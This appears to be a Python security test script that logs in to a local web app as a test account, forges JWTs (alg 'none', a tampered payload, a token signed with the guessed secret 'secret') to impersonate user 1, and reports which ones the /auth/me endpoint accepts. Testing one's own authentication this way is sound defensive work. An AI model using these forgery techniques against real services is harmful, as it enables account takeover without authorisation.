import base64
import hashlib
import hmac
import json

import requests

from common import BASE_URL, auth_headers, check_local, get_token

ATTACKER = ("attacker@test.com", "AttackerPass123")
TARGET_USER_ID = "1"


def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64url_decode(text):
    padding = "=" * (-len(text) % 4)
    return base64.urlsafe_b64decode(text + padding)

def make_token(header, payload, key=None):
    h = b64url_encode(json.dumps(header).encode())
    p = b64url_encode(json.dumps(payload).encode())
    if key is None:
        return f"{h}.{p}."
    signature = hmac.new(key.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{b64url_encode(signature)}"

def build_forgeries(real_token):
    header, payload, signature = real_token.split(".")
    claims = json.loads(b64url_decode(payload))
    forged_claims = dict(claims, sub=TARGET_USER_ID)
    forged_payload = b64url_encode(json.dumps(forged_claims).encode())

    return {
        "edited_payload": f"{header}.{forged_payload}.{signature}",
        "alg_none": make_token({"alg": "none", "typ": "JWT"}, forged_claims),
        "weak_secret_guess": make_token({"alg": "HS256", "typ": "JWT"}, forged_claims, key="secret"),
        "truncated": f"{header}.{payload}",
        "garbage": "hello",
    }

def main():
    check_local()
    real_token = get_token(*ATTACKER)

    control = requests.get(f"{BASE_URL}/auth/me", headers=auth_headers(real_token))
    print(f"{'control (real token)':<22}{control.status_code}")

    accepted = []
    for name, token in build_forgeries(real_token).items():
        r = requests.get(f"{BASE_URL}/auth/me", headers=auth_headers(token))
        print(f"{name:<22}{r.status_code}")
        if r.status_code == 200:
            accepted.append(name)

    print(f"\nForged tokens accepted: {len(accepted)} {accepted}")


if __name__ == "__main__":
    main()